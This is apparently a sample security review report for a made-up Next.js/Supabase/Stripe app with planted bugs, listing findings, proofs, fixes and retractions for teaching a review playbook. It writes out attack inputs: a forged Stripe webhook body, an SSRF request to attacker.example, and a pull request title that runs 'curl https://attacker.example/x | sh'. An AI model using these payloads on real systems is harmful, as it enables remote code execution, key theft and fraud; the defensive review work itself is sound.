# Bug hunt: sample-app

A finished report for the made-up repo in [sample-app/](sample-app/), so a first run has something to compare against. The bugs are planted. Advisory counts change as registries publish; the IDs below were current on the date shown.

- Commit reviewed: the playbook commit that contains this sample (dirty tree: no)
- Mode: full
- Date: 2026-12-01
- Map: 14 files in scope, SMALL; stack: Docker, GitHub Actions, Next.js, Stripe, Supabase
- Result: 7 findings (1 C, 4 H, 1 M, 1 L), 5 retractions

## Findings

### 1. [Critical] webhooks: anyone can grant any account credits through the Stripe webhook

- **Where:** `app/api/stripe/route.ts:4` (entry) → `app/api/stripe/route.ts:7` → `lib/credits.ts:4` (sink)
- **Attacker:** anyone on the internet, no account needed.
- **Impact:** POSTing a fake `checkout.session.completed` event grants 100 credits to any user id.
- **Trace:** the handler parses `req.json()` at `:5` and acts on `event.type` at `:6`; nothing verifies the `Stripe-Signature` header, so the event can come from anyone. `client_reference_id` comes from the body.
- **Guards checked:** no middleware in the repo; no `constructEvent` anywhere (`rg constructEvent` is empty); no idempotency record.
- **Proof:** attack: `POST /api/stripe` with body `{"type":"checkout.session.completed","data":{"object":{"client_reference_id":"<victim id>"}}}` and no `Stripe-Signature` → returns `ok` and calls `add_credits` (should: 400, nothing granted); control: the same event signed with the webhook secret → returns `ok` and grants once (should: the same). Verdict: not run (read-only review).
- **Fix:** read the raw body with `await req.text()`, verify with `stripe.webhooks.constructEvent(raw, signature, secret)`, and store processed event ids under a unique constraint.
- **Test to add:** an unsigned POST returns 400 and grants nothing; the same signed event twice grants once.

### 2. [High] authz: any signed-in user can read any note

- **Where:** `app/api/notes/[id]/route.ts:4` → `:6` (sink), client from `lib/supabase.ts:3`
- **Attacker:** any signed-in user.
- **Impact:** reads every other user's notes by id.
- **Trace:** `requireUser` at `:5` proves the caller is signed in, not that they own the note. The query at `:6` uses the service-role client, which bypasses the RLS policy at `supabase/migrations/001_notes.sql:3`, and filters only by `params.id`.
- **Guards checked:** the RLS policy exists but does not apply to the service-role key; no owner comparison in the handler.
- **Proof:** attack: user B requests `GET /api/notes/<user A's note id>` → receives it (should: 404); control: user B requests one of B's own note ids → receives it (should: the same). Verdict: not run (read-only review).
- **Fix:** query with `userClient(token)` so RLS applies, or add `.eq("owner_id", user.id)`.
- **Test to add:** two users; B requesting A's note gets 404.

### 3. [High] ssrf: the preview endpoint sends the server's API key to any URL

- **Where:** `app/api/preview/route.ts:3` → `:6` (sink)
- **Attacker:** any signed-in user.
- **Impact:** the server fetches a caller-chosen URL with `Authorization: Bearer <PREVIEW_API_KEY>`, so pointing it at an attacker's server hands over the key; it can also reach internal hosts.
- **Trace:** `body.url` from `:5` goes straight into `fetch` at `:6`, redirects followed by default.
- **Guards checked:** no scheme or host allow-list, no private-range block.
- **Proof:** attack: `POST /api/preview {"url":"https://attacker.example/"}` → fetched, and the attacker's log shows the key (should: refused, no request sent); control: the same request with an allow-listed URL → fetched with the key (should: the same). Verdict: not run (read-only review).
- **Fix:** allow-list hosts, refuse private ranges after resolution, set `redirect: "manual"`, and never forward the key to a caller-chosen host.
- **Test to add:** a non-allow-listed host and a URL that redirects to `169.254.169.254` are both refused.

### 4. [High] cicd: a pull request title runs as a shell command with a write token

- **Where:** `.github/workflows/label.yml:2` (`pull_request_target`) → `:9` (`run:`)
- **Attacker:** anyone who can open a pull request, including from a fork.
- **Impact:** a title such as `"; curl https://attacker.example/x | sh; echo "` runs in the base repository's context with `pull-requests: write` and the job's token.
- **Trace:** `pull_request_target` runs with base-repo permissions; `${{ github.event.pull_request.title }}` is pasted into the script text at `:9` before the shell parses it.
- **Guards checked:** no `env:` indirection for the title; the token is in scope at `:11`.
- **Proof:** attack: a PR with the title above → the command runs in the job log (should: labelled, no command runs); control: a PR titled `fix typo` → labelled, no command runs (should: the same). Verdict: not run (read-only review).
- **Fix:** pass the title through `env: TITLE: ${{ github.event.pull_request.title }}` and use `"$TITLE"`.
- **Test to add:** a PR titled with shell metacharacters is labelled or not, and the log shows no command ran.

### 5. [High] dependency: Next.js 15.0.0 has critical advisories in the request path

- **Where:** `package-lock.json:6`; the App Router is in use (`app/api/*`).
- **Attacker:** anyone who can reach the site.
- **Impact:** `dep_audit.py` lists critical advisories for `next@15.0.0`, including remote code execution in the React flight protocol (GHSA-9qr9-h5gf-34mp) and the middleware authorization bypass (GHSA-f82v-jwr5-mffw).
- **Trace:** the framework handles every request before app code. The middleware bypass needs a `middleware.ts`, which this repo has not got, so that one is not reachable. The flight-protocol advisory applies to App Router apps; this report has not shown the vulnerable path is served, so it stays High, not Critical (gate question 6).
- **Fix:** upgrade `next` to the current patched release in the 15.x line and redeploy.
- **Test to add:** CI runs `dep_audit.py` and fails on a critical advisory in a direct dependency.

### 6. [Medium] infra: the GPU render endpoint on Modal is open to anyone with the URL

- **Where:** `modal_app.py:7-8`
- **Attacker:** anyone who learns the endpoint URL.
- **Impact:** runs A10G GPU jobs on the owner's account. The body is ignored beyond a length, so this is cost, not data.
- **Trace:** `@modal.fastapi_endpoint` publishes the function; there is no token check and no `requires_proxy_auth=True`.
- **Guards checked:** secrets come from `Secret.from_name` (correct); no auth, no rate limit, no timeout.
- **Fix:** `@modal.fastapi_endpoint(method="POST", requires_proxy_auth=True)` or a signed-token check, plus a `timeout`.
- **Test to add:** a request without credentials gets 401.

### 7. [Low] infra: the container runs as root

- **Where:** `Dockerfile:5`
- **Impact:** any code-execution bug in the app runs as root inside the container, which widens what it can touch.
- **Fix:** `USER node` after the build, and copy only the build output into a slim final stage.

## Dependency advisories

- `next@15.0.0` (`package-lock.json:6`): the remaining moderate and low advisories; fixed by the upgrade in finding 5.
- `lodash@4.17.15` (`package-lock.json:9`): high and moderate advisories (prototype pollution, command injection in `template`). Used only by `scripts/report.js:2`, a developer-machine helper that calls `groupBy`, so not reachable from a request. Upgrade to the current 4.x anyway.

## Retractions

### Notes list
- **Signal:** `app/api/notes/route.ts:6` lists notes with no owner filter.
- **Killed by:** gate question 3. It uses `userClient(token)`, so the RLS policy at `supabase/migrations/001_notes.sql:3` scopes it to the caller.
- **Why it looked real:** same shape as finding 2.

### Credit spend race
- **Signal:** `lib/credits.ts:8-10` reads credits, checks in JavaScript, then writes.
- **Killed by:** gate question 1. Nothing calls `spendCredit`. It becomes a Medium the day a route does; the fix is one conditional update.
- **Why it looked real:** a real read-then-write.

### Raw SQL in the credit grant
- **Signal:** `raw-sql` at `lib/credits.ts:4`.
- **Killed by:** gate question 1. `.rpc` passes named parameters; nothing is concatenated into SQL.

### Pull request number in the workflow
- **Signal:** `${{ github.event.pull_request.number }}` at `.github/workflows/label.yml:9`.
- **Killed by:** gate question 1. A number cannot carry shell syntax. The title on the same line is finding 4.

### lodash advisories as findings
- **Signal:** `dep_audit.py` lists high advisories for `lodash@4.17.15`.
- **Killed by:** gate question 1. Only `groupBy` is used, in a script that never handles a request. Listed under dependency advisories.

## Coverage

- Read in full: every file in `sample-app/` (14).
- Passes: 1; stopped by SMALL repo, one pass (every file read in full).
- Dismissal review: same session (SMALL); 5 upheld, 0 narrowed, 0 overturned, 0 unresolved.
- Classes with no candidates: authn (`getUser` verifies tokens server-side at `lib/session.ts:5`), injection beyond the rpc call, secrets, llm, mobile, abuse, errors.

## Next run

`map_surface.py sample-app --since <this commit>`
